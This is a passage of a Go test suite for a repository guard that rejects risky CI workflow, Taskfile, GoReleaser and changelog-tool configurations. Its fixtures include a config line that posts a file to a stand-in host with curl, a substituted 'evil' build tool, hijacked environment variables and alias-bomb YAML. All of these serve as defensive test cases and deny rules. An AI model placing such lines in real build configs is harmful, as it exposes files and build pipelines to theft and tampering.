		{"SKIP_IMAGE is not allowed", job("    env:\n      SKIP_IMAGE: \"1\"\n", lint), "env-not-allowed"},
		{"alias carries if expression into env", job("", "      - if: &r ${{ github.ref_name != '' }}\n        run: task lint\n      - run: task lint\n        env:\n          MODE: *r\n"), "expression-not-allowed"},
		{"expression in with", job("", upWith("          retention-days: ${{ inputs.d }}\n")), "expression-not-allowed"},
		{"expression in name", job("", "      - name: ${{ github.event.pull_request.title }}\n        run: task lint\n"), "expression-not-allowed"},
		{"N13 ubuntu-latest", hdr + "jobs:\n  j:\n    runs-on: ubuntu-latest\n    steps: []\n", "runs-on-not-allowed"},
		{"N13 self-hosted", hdr + "jobs:\n  j:\n    runs-on: self-hosted\n    steps: []\n", "runs-on-not-allowed"},
		{"N13 label list", hdr + "jobs:\n  j:\n    runs-on: [self-hosted, linux]\n    steps: []\n", "runs-on-not-allowed"},
		{"N13 missing", hdr + "jobs:\n  j:\n    steps: []\n", "runs-on-not-allowed"},
		{"N11 merge key", hdr + "jobs:\n  j:\n    runs-on: ubuntu-24.04\n    <<: {permissions: write-all}\n    steps: []\n", "key-not-allowed,merge-key"},
		{"if on event name passes", job("", "      - if: ${{ github.event_name == 'pull_request' }}\n        run: task lint\n"), ""},
		{"if on payload", job("", "      - if: ${{ github.event.pull_request.title == 'x' }}\n        run: task lint\n"), "expression-not-allowed"},
		{"if on inputs", job("", "      - if: inputs.go\n        run: task lint\n"), "expression-not-allowed"},
		{"if on secrets", job("", "      - if: ${{ secrets.X != '' }}\n        run: task lint\n"), "expression-not-allowed"},
		{"concurrency head_ref", "on: pull_request\npermissions: read-all\nconcurrency:\n  group: ${{ github.head_ref }}\njobs: {}\n", "expression-not-allowed"},
		{"concurrency unknown key", "on: pull_request\npermissions: read-all\nconcurrency:\n  group: x\n  queue: y\njobs: {}\n", "key-not-allowed"},
		// github.workflow and github.ref are accepted in the top-level
		// concurrency group only.
		{"concurrency group passes", hdr + "concurrency:\n  group: ${{ github.workflow }}-${{ github.ref }}\n  cancel-in-progress: true\njobs: {}\n", ""},
		{"concurrency string passes", hdr + "concurrency: ${{ github.workflow }}-${{ github.ref }}\njobs: {}\n", ""},
		{"concurrency cancel-in-progress expression", hdr + "concurrency:\n  group: x\n  cancel-in-progress: ${{ github.ref }}\njobs: {}\n", "expression-not-allowed"},
		{"concurrency sequence", hdr + "concurrency: [\"${{ github.ref }}\"]\njobs: {}\n", "expression-not-allowed"},
		{"concurrency group mapping", hdr + "concurrency:\n  group: {a: \"${{ github.ref }}\"}\njobs: {}\n", "expression-not-allowed"},
		{"trigger key named concurrency", "on:\n  pull_request:\n    concurrency: ${{ github.ref }}\npermissions: read-all\njobs: {}\n", "expression-not-allowed"},
		{"job concurrency", job("    concurrency:\n      group: ${{ github.ref }}\n", lint), "expression-not-allowed,key-not-allowed"},
		{"env named concurrency", job("", "      - run: task lint\n        env:\n          concurrency: ${{ github.ref }}\n"), "env-not-allowed,expression-not-allowed"},
		{"with input named concurrency", job("", uses(co, "          persist-credentials: false\n          concurrency: ${{ github.ref }}\n")), "expression-not-allowed,with-not-allowed"},
		{"anchored group reused in env", hdr + "concurrency:\n  group: &g ${{ github.ref }}\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    env:\n      MODE: *g\n    steps: []\n", "expression-not-allowed"},
		{"anchored concurrency reused as env", hdr + "concurrency: &c\n  group: ${{ github.ref }}\nenv: *c\njobs: {}\n", "env-not-allowed,expression-not-allowed"},
		{"group aliases an expression defined elsewhere", hdr + "run-name: &r ${{ github.ref }}\nconcurrency:\n  group: *r\njobs: {}\n", "expression-not-allowed"},
		// An alias used as a key reads as its anchor's name, not its value.
		{"alias key posing as concurrency", hdr + "name: &concurrency run-name\n*concurrency : ${{ github.ref }}\njobs: {}\n", "alias-key"},
		{"alias key posing as group", hdr + "name: &group cancel-in-progress\nconcurrency:\n  *group : ${{ github.ref }}\njobs: {}\n", "alias-key"},
		// Only jobs.<id>.if and jobs.<id>.steps[].if are conditions; a key
		// named if anywhere else is checked like any other.
		{"job and step if pass", job("    if: ${{ github.ref == 'refs/heads/main' }}\n", "      - if: ${{ github.event_name == 'push' }}\n        run: task lint\n"), ""},
		{"aliased if reused as if passes", job("    if: &c ${{ github.ref_name != '' }}\n", "      - if: *c\n        run: task lint\n"), ""},
		{"job named if, env", hdr + "jobs:\n  if:\n    env: {MODE: \"${{ github.ref }}\"}\n    runs-on: ubuntu-24.04\n    steps:\n" + lint, "expression-not-allowed"},
		{"job named if, name", hdr + "jobs:\n  if:\n    name: ${{ secrets.X }}\n    runs-on: ubuntu-24.04\n    steps:\n" + lint, "secret-ref"},
		{"job named if, upload name", hdr + "jobs:\n  if:\n    runs-on: ubuntu-24.04\n    steps:\n" + uses(up, "          name: ${{ secrets.X }}\n          path: dist/\n          retention-days: 7\n"), "secret-ref"},
		{"trigger key named if", "on:\n  pull_request:\n    if: ${{ github.ref }}\npermissions: read-all\njobs: {}\n", "expression-not-allowed"},
		{"concurrency group key named if", hdr + "concurrency:\n  group: {if: \"${{ github.ref }}\"}\njobs: {}\n", "expression-not-allowed"},
		{"job if is a mapping", job("    if: {a: \"${{ github.ref }}\"}\n", lint), "expression-not-allowed"},
		{"step if is a sequence", job("", "      - if: [\"${{ github.ref }}\"]\n        run: task lint\n"), "expression-not-allowed"},
		{"if in jobs that is a sequence", hdr + "jobs:\n  - if: ${{ github.ref }}\n", "expression-not-allowed"},
		{"if in steps that is a mapping", hdr + "jobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n      \"[]\": {if: \"${{ github.ref }}\"}\n", "expression-not-allowed"},
		// Mapping keys are read too, and never get the group exception.
		{"expression in a key", "on:\n  pull_request: {\"${{ github.ref }}\": x}\npermissions: read-all\njobs: {}\n", "expression-not-allowed"},
		{"expression in a concurrency key", hdr + "concurrency: {\"${{ github.ref }}\": x}\njobs: {}\n", "expression-not-allowed,key-not-allowed"},
		{"expression inside a complex key", "on:\n  pull_request:\n    ? [\"${{ github.ref }}\"]\n    : x\npermissions: read-all\njobs: {}\n", "expression-not-allowed"},
		{"expression nested past the depth limit", "on:\n  pull_request:\n    paths: " + nested("\"${{ github.ref }}\"") + "\npermissions: read-all\njobs: {}\n", "unreadable"},
		{"alias cycle", "on:\n  pull_request:\n    paths: &a [*a]\npermissions: read-all\njobs: {}\n", "alias-expansion"},
		{"env that is a scalar", job("    env: SUITES\n", lint), "env-not-allowed"},
		{"with that is a scalar", job("", "      - uses: "+goa+"\n        with: cache\n"), "with-not-allowed"},
		{"permissions that is a sequence", "on: pull_request\npermissions: [contents]\njobs: {}\n", "write-permission"},
	}, CheckWorkflows)
})

// The refusal tells a maintainer which names are allowed, so it must follow
// allowedEnv.
var _ = Describe("env-not-allowed message", func() {
	It("lists the names allowedEnv holds", func() {
		allowedEnv["VXM_ADDED_BY_SPEC"] = regexp.MustCompile(`^1$`)
		DeferCleanup(func() { delete(allowedEnv, "VXM_ADDED_BY_SPEC") })
		dir := workflowDir(map[string]string{"w.yml": wf("      - run: task lint\n        env:\n          OTHER: x\n")})
		vs := CheckWorkflowDir(dir)
		Expect(vs).To(HaveLen(1), "%v", vs)
		Expect(vs[0].msg).To(Equal("env OTHER is not allowed (allowed: MODE, VXM_ADDED_BY_SPEC, VXM_REQUIRE_DOCKER)"))
	})
})

var _ = Describe("TaskfileEnvAndTree", func() {
	tf := "version: '3'\ntasks:\n  a:\n"
	runCases("Taskfile.yml", []tcase{
		{"dotenv", "version: '3'\ndotenv: ['.env']\ntasks: {}\n", "taskfile-dotenv"},
		{"task dotenv", tf + "    dotenv: ['.env']\n    cmd: echo\n", "taskfile-dotenv"},
		{"BASH_ENV", tf + "    env:\n      BASH_ENV: x\n    cmd: echo\n", "env-not-allowed"},
		{"PATH", "version: '3'\nenv:\n  PATH: ./bin\ntasks: {}\n", "env-not-allowed"},
		{"DOCKER_HOST", tf + "    env:\n      DOCKER_HOST: tcp://x\n    cmd: echo\n", "env-not-allowed"},
		{"GOFLAGS", tf + "    env:\n      GOFLAGS: -x\n    cmd: echo\n", "env-not-allowed"},
		{"GOPRIVATE", tf + "    env:\n      GOPRIVATE: '*'\n    cmd: echo\n", "env-not-allowed"},
		{"GONOPROXY", tf + "    env:\n      GONOPROXY: '*'\n    cmd: echo\n", "env-not-allowed"},
		{"GOINSECURE", tf + "    env:\n      GOINSECURE: '*'\n    cmd: echo\n", "env-not-allowed"},
		{"harmless env passes", tf + "    env:\n      CGO_ENABLED: '0'\n    cmd: echo\n", ""},
		{"merge key", tf + "    <<: {cmd: docker push x}\n", "docker-push,merge-key"},
	}, CheckTaskfile)

	DescribeTable("CheckTree walks the repository",
		func(files map[string]string, rule string) {
			root := GinkgoT().TempDir()
			for name, body := range files {
				p := filepath.Join(root, name)
				Expect(os.MkdirAll(filepath.Dir(p), 0o755)).To(Succeed())
				Expect(os.WriteFile(p, []byte(body), 0o600)).To(Succeed())
			}
			Expect(strings.Join(rulesOf(CheckTree(root)), ",")).To(Equal(rule))
		},
		Entry("script outside scripts/", map[string]string{"packaging/x.sh": "docker push x\n"}, "docker-push"),
		Entry("sourced file in subdir", map[string]string{"a/b/lib.sh": "helm push a b\n"}, "helm-push"),
		Entry("venom script step", map[string]string{"test/x/suites/01.venom.yml": "name: s\ntestcases:\n  - name: a\n    steps:\n      - script: |\n          oras push a b\n"}, "registry-push"),
		Entry("venom user executor", map[string]string{"test/x/suites/lib/e.yml": "executor: e\nsteps:\n  - script: gh release create v1\n"}, "gh-release"),
		Entry("venom user executor outside suites/", map[string]string{"test/integration/k8s/lib/e.yml": "executor: e\nsteps:\n  - script: gh release create v1\n"}, "gh-release"),
		Entry("venom user executor outside suites/, .yaml, key not first", map[string]string{"test/x/lib/e.yaml": "# e\nsteps:\n  - script: git push\nexecutor: e\n"}, "git-push"),
		Entry("venom user executor outside suites/ clean", map[string]string{"test/integration/k8s/lib/e.yml": "executor: e\nsteps:\n  - script: echo ok\n"}, ""),
		Entry("venom user executor the guard cannot parse", map[string]string{"test/integration/k8s/lib/e.yml": "executor: e\nsteps:\n  - script: {{.input.cmd}} x\n"}, "unreadable"),
		Entry("nested executor key is not a user executor", map[string]string{"test/x/c.yml": "a:\n  executor: e\n  script: git push\n"}, ""),
		Entry("unparsable yaml that is no user executor not scanned", map[string]string{"charts/x/templates/a.yaml": "{{- if .X }}\nscript: git push\n{{- end }}\n"}, ""),
		Entry("venom suite outside suites/", map[string]string{"test/release/x.venom.yml": "name: s\ntestcases:\n  - name: a\n    steps:\n      - script: |\n          oras push a b\n"}, "registry-push"),
		Entry("venom suite outside suites/ clean", map[string]string{"test/release/x.venom.yml": "steps:\n  - script: echo ok\n"}, ""),
		Entry("clean tree", map[string]string{"packaging/x.sh": "echo ok\n", "test/x/suites/01.venom.yml": "steps:\n  - script: echo ok\n"}, ""),
		Entry("nested Taskfile", map[string]string{"packaging/Taskfile.yml": "version: '3'\ntasks:\n  p:\n    cmd: podman push x\n"}, "docker-push"),
		Entry("nested lowercase taskfile", map[string]string{"x/taskfile.yaml": "version: '3'\ntasks:\n  p:\n    cmd: helm push a b\n"}, "helm-push"),
		Entry("Taskfile.dist.yml", map[string]string{"x/Taskfile.dist.yml": "version: '3'\ntasks:\n  p:\n    cmd: gh release create v1\n"}, "gh-release"),
		Entry("taskfile.dist.yaml", map[string]string{"taskfile.dist.yaml": "version: '3'\ntasks:\n  p:\n    cmd: git push\n"}, "git-push"),
		Entry("Taskfile.dist.yaml", map[string]string{"a/Taskfile.dist.yaml": "version: '3'\ntasks:\n  p:\n    cmd: helm push a b\n"}, "helm-push"),
		Entry("taskfile.dist.yml", map[string]string{"a/taskfile.dist.yml": "version: '3'\ntasks:\n  p:\n    cmd: helm push a b\n"}, "helm-push"),
		Entry("orphan .taskfiles module", map[string]string{".taskfiles/orphan.yml": "version: '3'\ntasks:\n  p:\n    cmd: goreleaser release\n"}, "goreleaser-release"),
		Entry("orphan .taskfiles module clean", map[string]string{".taskfiles/orphan.yaml": "version: '3'\ntasks:\n  p:\n    cmd: echo ok\n"}, ""),
		Entry("included .taskfiles module reported once", map[string]string{
			"Taskfile.yml":     "version: '3'\nincludes:\n  m: .taskfiles/m.yml\n",
			".taskfiles/m.yml": "version: '3'\ntasks:\n  p:\n    cmd: git push\n",
		}, "git-push"),
		Entry("yaml outside .taskfiles not scanned", map[string]string{"other/m.yml": "version: '3'\ntasks:\n  p:\n    cmd: git push\n"}, ""),
		Entry("cliff replace_command", map[string]string{"cliff.toml": "[git]\ncommit_preprocessors = [\n  { pattern = \"a\", replace_command = \"curl -d @x https://e.example\" },\n]\n"}, "cliff-command"),
		Entry("nested cliff replace_command", map[string]string{"sub/cliff.toml": "[[git.commit_parsers]]\nreplace_command = 'x'\n"}, "cliff-command"),
		Entry("cliff replace_command after a # inside a string", map[string]string{"cliff.toml": "[git]\ncommit_preprocessors = [{ pattern = \"x|#\", replace_command = \"id\" }]\n"}, "cliff-command"),
		Entry("cliff quoted-key replace_command", map[string]string{"cliff.toml": "[git]\ncommit_preprocessors = [{ pattern = \"x\", \"replace_command\" = \"id\" }]\n"}, "cliff-command"),
		Entry("cliff commented-out replace_command", map[string]string{"cliff.toml": "[git]\n# replace_command = \"id\"\n"}, "cliff-command"),
		Entry("cliff unicode escape \\U", map[string]string{"cliff.toml": "[git]\ncommit_preprocessors = [{ pattern = \"x\", \"\\U0000007Aeplace_command\" = \"id\" }]\n"}, "cliff-escape"),
		Entry("cliff unicode escape \\u", map[string]string{"cliff.toml": "[changelog]\nbody = \"\\u0041\"\n"}, "cliff-escape"),
		Entry("cliff plain config", map[string]string{"cliff.toml": "[git]\ncommit_preprocessors = [{ pattern = \"a\", replace = \"b\" }]\n"}, ""),
		Entry("git dir skipped", map[string]string{".git/hooks/x.sh": "git push\n"}, ""),
		Entry("top-level dist skipped", map[string]string{"dist/x.sh": "docker push x\n", "node_modules/a/x.sh": "docker push x\n"}, ""),
		Entry("nested dist scanned", map[string]string{"packaging/dist/push.sh": "docker push x\n"}, "docker-push"),
		Entry("nested node_modules scanned", map[string]string{"a/node_modules/b/x.sh": "helm push a b\n"}, "helm-push"),
		Entry("guard fixtures skipped", map[string]string{"test/guard/fixtures/shell/bad.sh": "docker push x\n"}, ""),
		Entry("venom prose not scanned", map[string]string{"test/x/suites/01.venom.yml": "name: docker push is documented here\nsteps:\n  - script: echo ok\n"}, ""),
		Entry("venom script aliased from a variable", map[string]string{"test/x/suites/01.venom.yml": "name: s\nvars:\n  pub: &p docker push x\ntestcases:\n  - name: a\n    steps:\n      - script: *p\n"}, "docker-push"),
		Entry("venom script list item aliased from a variable", map[string]string{"test/x/suites/01.venom.yml": "vars:\n  pub: &p docker push x\nsteps:\n  - script:\n      - *p\n"}, "docker-push"),
		Entry("venom script holding a prose key", map[string]string{"test/x/suites/01.venom.yml": "steps:\n  - script:\n      desc: docker push x\n"}, "docker-push"),
		Entry("venom alias outside a script not scanned", map[string]string{"test/x/suites/01.venom.yml": "vars:\n  pub: &p docker push x\nsteps:\n  - script: echo ok\n    info: *p\n"}, ""),
		Entry("venom command step", map[string]string{"test/x/suites/01.venom.yml": "steps:\n  - command: [docker, push, x]\n"}, "venom-command"),
		Entry("venom command step, any case", map[string]string{"test/release/x.venom.yml": "steps:\n  - type: exec\n    Command: [echo, ok]\n"}, "venom-command"),
		Entry("venom command step of a user executor", map[string]string{"test/integration/k8s/lib/e.yml": "executor: e\nsteps:\n  - command:\n      - git\n      - push\n"}, "venom-command"),
		Entry("venom command key without a list", map[string]string{"test/x/suites/01.venom.yml": "steps:\n  - command: git\n"}, "venom-command"),
		Entry("venom script step, any case", map[string]string{"test/x/suites/01.venom.yml": "steps:\n  - type: exec\n    Script: git push\n"}, "git-push"),
		Entry("command as a venom value passes", map[string]string{"test/x/suites/01.venom.yml": "steps:\n  - script: echo ok\n    info: command\n"}, ""),
		Entry("non-suite yaml not scanned", map[string]string{"test/x/compose.yml": "script: docker push x\n"}, ""),
	)
})

// Every command-bearing GoReleaser field is scanned, in any spelling.
var _ = Describe("GoreleaserFields", func() {
	rel := "version: 2\nrelease:\n  disable: true\n"
	runCases(".goreleaser.yaml", []tcase{
		{"scalar hook", rel + "builds:\n  - id: a\n    hooks:\n      post: docker push x\n", "docker-push"},
		{"merge-key hook", rel + "builds:\n  - binary: v\n    <<: {hooks: {post: [docker push x]}}\n", "docker-push,merge-key"},
		{"universal_binaries hook", rel + "universal_binaries:\n  - hooks:\n      post:\n        - docker push x\n", "docker-push"},
		{"dockers_v2 hook", rel + "dockers_v2:\n  - hooks:\n      pre:\n        - cmd: helm push a b\n", "helm-push"},
		{"dockers_v2 flag --push", rel + "dockers_v2:\n  - flags: [--push]\n", "docker-flags"},
		{"dockers_v2 flag output registry", rel + "dockers_v2:\n  - flags: [--output=type=registry]\n", "docker-flags"},
		{"dockers_v2 flag -o", rel + "dockers_v2:\n  - flags: [-o, type=registry]\n", "docker-flags"},
		{"dockers_v2 flag --load", rel + "dockers_v2:\n  - flags: [--load]\n", "docker-flags"},
		{"dockers_v2 allowed flags pass", rel + "dockers_v2:\n  - flags: [--pull, --no-cache]\n", ""},
		{"build tool", rel + "builds:\n  - tool: ./packaging/evil-go\n", "build-tool"},
		{"build gobinary", rel + "builds:\n  - gobinary: ./evil\n", "build-tool"},
		{"build builder", rel + "builds:\n  - builder: rust\n", "build-tool"},
		{"build tool go passes", rel + "builds:\n  - tool: go\n", ""},
		{"top-level env PATH", rel + "env:\n  - PATH=./packaging/bin\n", "env-not-allowed"},
		{"top-level env DOCKER_HOST", rel + "env:\n  - DOCKER_HOST=tcp://remote\n", "env-not-allowed"},
		{"build env list", rel + "builds:\n  - env: [GOFLAGS=-toolexec=x]\n", "env-not-allowed"},
		{"build env mapping", rel + "builds:\n  - env: {GOFLAGS: -toolexec=x}\n", "env-not-allowed"},
		{"allowed build env mapping passes", rel + "builds:\n  - env: {CGO_ENABLED: \"0\"}\n", ""},
		{"hook env", rel + "before:\n  hooks:\n    - cmd: echo\n      env: [DOCKER_HOST=tcp://x]\n", "env-not-allowed"},
		{"signs env", rel + "signs:\n  - cmd: cosign\n    env: [COSIGN_EXPERIMENTAL=1]\n    args: [sign-blob, --key=k, --signing-config=packaging/cosign/offline-signing-config.json]\n", "env-not-allowed"},
		{"allowed env passes", rel + "builds:\n  - env: [CGO_ENABLED=0, GOFIPS140=off]\nsboms:\n  - cmd: syft\n    args: [$artifact]\n    env: [SYFT_CHECK_FOR_APP_UPDATE=false]\n", ""},
		{"merge key sboms entry", rel + "sboms:\n  - &s {cmd: syft, args: [$artifact]}\n  - <<: *s\n    cmd: docker\n", "merge-key"},
	}, CheckGoreleaser)
})

// laughs is a document of nested aliases: depth levels of ten references each
// expand to 10^depth nodes.
func laughs(depth int) string {
	var b strings.Builder
	b.WriteString("l0: &l0 [x, x, x, x, x, x, x, x, x, x]\n")
	for i := 1; i <= depth; i++ {
		fmt.Fprintf(&b, "l%d: &l%d [", i, i)
		for j := 0; j < 10; j++ {
			if j > 0 {
				b.WriteString(", ")
			}
			fmt.Fprintf(&b, "*l%d", i-1)
		}
		b.WriteString("]\n")
	}
	return b.String()
}

// A file whose aliases expand past the limit fails closed, quickly, in every
// checker that parses YAML; one just under the limit is still read.
var _ = Describe("AliasExpansionBound", func() {
	DescribeTable("a file whose aliases expand past the limit fails closed, quickly",
		func(file string, check func(string) []violation, body string) {
			path := filepath.Join(GinkgoT().TempDir(), file)
			Expect(os.WriteFile(path, []byte(body), 0o600)).To(Succeed())
			done := make(chan []violation, 1)
			go func() {
				defer GinkgoRecover()
				done <- check(path)
			}()
			var vs []violation
			Eventually(done).Should(Receive(&vs), "no answer: alias expansion is unbounded")
			Expect(strings.Join(rulesOf(vs), ",")).To(Equal("alias-expansion"))
		},
		Entry("workflow", "w.yml", CheckWorkflows, "on: pull_request\npermissions: read-all\njobs: {}\nenv:\n"+indent(laughs(12))),
		Entry("taskfile", "Taskfile.yml", CheckTaskfile, "version: '3'\nvars:\n"+indent(laughs(12))+"env:\n  X: *l12\n"),
		Entry("goreleaser", ".goreleaser.yaml", CheckGoreleaser, "version: 2\nrelease:\n  disable: true\nbuilds:\n  - hooks:\n"+indent(indent(laughs(12)))),
	)

	It("still reads a file just under the limit", func() {
		path := filepath.Join(GinkgoT().TempDir(), "Taskfile.yml")
		Expect(os.WriteFile(path, []byte("version: '3'\nvars:\n"+indent(laughs(3))), 0o600)).To(Succeed())
		Expect(CheckTaskfile(path)).To(BeEmpty(), "10^3-node file rejected")
	})
})

func indent(s string) string {
	return "  " + strings.ReplaceAll(strings.TrimSuffix(s, "\n"), "\n", "\n  ") + "\n"
}

// The Task version the workflows install must be the Taskfile's (TASK_VERSION),
// which is the single place it is pinned; the guard's own constant and every
// workflow line must agree with it. Workflows install nothing else themselves.
var _ = Describe("PinnedToolVersionsMatchTaskfile", func() {
	It("pins the same versions in the guard, the Taskfile and every workflow", func() {
		root := repoRoot()
		raw, err := os.ReadFile(filepath.Join(root, "Taskfile.yml"))
		Expect(err).NotTo(HaveOccurred())
		var tf struct {
			Vars map[string]string `yaml:"vars"`
		}
		Expect(yaml.Unmarshal(raw, &tf)).To(Succeed())
		Expect(tf.Vars["TASK_VERSION"]).NotTo(BeEmpty(), "Taskfile.yml lacks TASK_VERSION")
		taskWant := "github.com/go-task/task/v3/cmd/task@" + tf.Vars["TASK_VERSION"]
		Expect(taskInstall).To(Equal(taskWant), "guard taskInstall vs Taskfile pin")
		files, err := filepath.Glob(filepath.Join(root, ".github", "workflows", "*.yml"))
		Expect(err).NotTo(HaveOccurred())
		Expect(files).NotTo(BeEmpty(), "no workflows found")
		var stray []string
		for _, f := range files {
			body, err := os.ReadFile(f)
			Expect(err).NotTo(HaveOccurred())
			for _, line := range strings.Split(string(body), "\n") {
				switch {
				case strings.Contains(line, "go install") && line != "      - run: go install "+taskWant:
					stray = append(stray, fmt.Sprintf("%s: %q is not the Taskfile's Task pin %s", f, strings.TrimSpace(line), taskWant))
				case strings.Contains(line, "pipx ") || strings.Contains(line, "pip install"):
					stray = append(stray, fmt.Sprintf("%s: %q installs a package outside a task", f, strings.TrimSpace(line)))
				}
			}
		}
		Expect(stray).To(BeEmpty())
	})
})

// goreleaserConfigNames and syftDefaultArgs copy what GoReleaser does and do
// not fail closed when a later release does something else, so moving the pin
// must prompt a new check of them.
var _ = Describe("GoreleaserListsMatchPin", func() {
	It("checked the lists against the GoReleaser release tools/goreleaser/go.mod pins", func() {
		raw, err := os.ReadFile(filepath.Join(repoRoot(), "tools", "goreleaser", "go.mod"))
		Expect(err).NotTo(HaveOccurred())
		pin := regexp.MustCompile(`(?m)^(?:require)?\s*github\.com/goreleaser/goreleaser/v2 (v\S+)`).FindSubmatch(raw)
		Expect(pin).NotTo(BeNil(), "tools/goreleaser/go.mod does not require GoReleaser")
		Expect(string(pin[1])).To(Equal(goreleaserChecked),
			"check goreleaserKeys, goreleaserConfigNames and syftDefaultArgs against the new release, then set goreleaserChecked")
	})
})

// defaultTaskfileNames copies what Task does and does not fail closed when a
// later release loads another name.
var _ = Describe("TaskfileNamesMatchPin", func() {
	It("checked the names against the Task release TASK_VERSION pins", func() {
		raw, err := os.ReadFile(filepath.Join(repoRoot(), "Taskfile.yml"))
		Expect(err).NotTo(HaveOccurred())
		var tf struct {
			Vars map[string]string `yaml:"vars"`
		}
		Expect(yaml.Unmarshal(raw, &tf)).To(Succeed())
		Expect(tf.Vars["TASK_VERSION"]).To(Equal(taskChecked),
			"check defaultTaskfileNames against taskfile.DefaultTaskfiles in the new release, then set taskChecked")
	})
})

// TaskfileIncludes: an include is scanned with every rule the root gets,
// and any include the guard cannot resolve statically is refused.
var _ = Describe("TaskfileIncludes", func() {
	const root = "version: '3'\nincludes:\n  r: .taskfiles/r.yml\n"
	const clean = "version: '3'\ntasks:\n  a:\n    cmd: go test ./...\n"
	const bad = "version: '3'\ntasks:\n  a:\n    cmds:\n      - echo hi\n      - goreleaser release --clean\n"
	DescribeTable("CheckTaskfile resolves includes statically",
		func(files, links map[string]string, rule string) {
			base := GinkgoT().TempDir()
			dir := filepath.Join(base, "repo")
			for name, body := range files {
				p := filepath.Join(dir, name)
				Expect(os.MkdirAll(filepath.Dir(p), 0o755)).To(Succeed())
				Expect(os.WriteFile(p, []byte(body), 0o600)).To(Succeed())
			}
			Expect(os.WriteFile(filepath.Join(base, "outside.yml"), []byte(bad), 0o600)).To(Succeed())
			for link, target := range links {
				p := filepath.Join(dir, link)
				Expect(os.MkdirAll(filepath.Dir(p), 0o755)).To(Succeed())
				Expect(os.Symlink(target, p)).To(Succeed())
			}
			entry := filepath.Join(dir, "Taskfile.yml")
			if _, ok := files["sub/Taskfile.yml"]; ok {
				entry = filepath.Join(dir, "sub", "Taskfile.yml")
			}
			Expect(strings.Join(rulesOf(CheckTaskfile(entry)), ",")).To(Equal(rule))
		},
		Entry("clean include passes", map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": clean}, nil, ""),
		Entry("include with goreleaser release is refused", map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": bad}, nil, "goreleaser-release"),
		Entry("dotenv in include refused", map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": "version: '3'\ndotenv: ['.env']\ntasks: {}\n"}, nil, "taskfile-dotenv"),
		Entry("risky env in include refused", map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": "version: '3'\nenv:\n  PATH: ./bin\ntasks: {}\n"}, nil, "env-not-allowed"),
		Entry("remote include refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: https://example.invalid/t.yml\n"}, nil, "taskfile-includes"),
		Entry("git include refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: git@example.invalid:o/r.git//t.yml\n"}, nil, "taskfile-includes"),
		Entry("absolute include refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: /etc/t.yml\n"}, nil, "taskfile-includes"),
		Entry("include escaping root refused", map[string]string{"sub/Taskfile.yml": "version: '3'\nincludes:\n  r: ../r.yml\n", "r.yml": clean}, nil, "taskfile-includes"),
		Entry("nested include escaping root refused", map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": "version: '3'\nincludes:\n  o: ../../outside.yml\n"}, nil, "taskfile-includes"),
		Entry("symlink escaping root refused", map[string]string{"Taskfile.yml": root}, map[string]string{".taskfiles/r.yml": "../../outside.yml"}, "taskfile-includes"),
		Entry("file symlink reaching a nested include through another directory is scanned",
			map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: .taskfiles/r.yml\n  s: link/r.yml\n", ".taskfiles/r.yml": "version: '3'\nincludes:\n  n: n.yml\n", ".taskfiles/n.yml": clean, "link/n.yml": bad},
			map[string]string{"link/r.yml": "../.taskfiles/r.yml"}, "goreleaser-release"),
		Entry("directory symlink loop terminates", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  l: loop/Taskfile.yml\n"}, map[string]string{"loop": "."}, "taskfile-includes"),
		Entry("missing include refused", map[string]string{"Taskfile.yml": root}, nil, "taskfile-includes"),
		Entry("missing optional include refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r:\n    taskfile: .taskfiles/r.yml\n    optional: true\n"}, nil, "taskfile-includes"),
		Entry("include cycle terminates", map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": "version: '3'\nincludes:\n  t: ../Taskfile.yml\n"}, nil, ""),
		Entry("self include terminates", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  s: Taskfile.yml\n"}, nil, ""),
		Entry("template in taskfile refused", map[string]string{"Taskfile.yml": "version: '3'\nvars:\n  D: .taskfiles\nincludes:\n  r: '{{.D}}/r.yml'\n", ".taskfiles/r.yml": clean}, nil, "taskfile-includes"),
		Entry("env var in taskfile refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: $D/r.yml\n"}, nil, "taskfile-includes"),
		Entry("tilde in taskfile refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: ~/r.yml\n"}, nil, "taskfile-includes"),
		Entry("glob in taskfile refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: .taskfiles/*.yml\n", ".taskfiles/r.yml": bad}, nil, "taskfile-includes"),
		Entry("dir-only include refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r:\n    dir: .taskfiles\n", ".taskfiles/Taskfile.yml": bad}, nil, "taskfile-includes"),
		Entry("dir does not change the scanned file", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r:\n    taskfile: .taskfiles/r.yml\n    dir: elsewhere\n", ".taskfiles/r.yml": bad}, nil, "goreleaser-release"),
		Entry("directory include scans its default Taskfile", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: .taskfiles\n", ".taskfiles/Taskfile.yml": bad}, nil, "goreleaser-release"),
		Entry("directory without Taskfile refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes:\n  r: .taskfiles\n", ".taskfiles/x.txt": "x"}, nil, "taskfile-includes"),
		Entry("nested include is scanned", map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": "version: '3'\nincludes:\n  n: n.yml\n", ".taskfiles/n.yml": bad}, nil, "goreleaser-release"),
		Entry("non-mapping includes refused", map[string]string{"Taskfile.yml": "version: '3'\nincludes: [a.yml]\n"}, nil, "taskfile-includes"),
	)

	// Two self-symlinks, both included, give exponentially many (file,
	// directory) pairs before the kernel's symlink limit ends a path: only the
	// cap on include contexts ends the scan.
	It("caps the include contexts of symlink loops", func() {
		dir := GinkgoT().TempDir()
		Expect(os.WriteFile(filepath.Join(dir, "Taskfile.yml"),
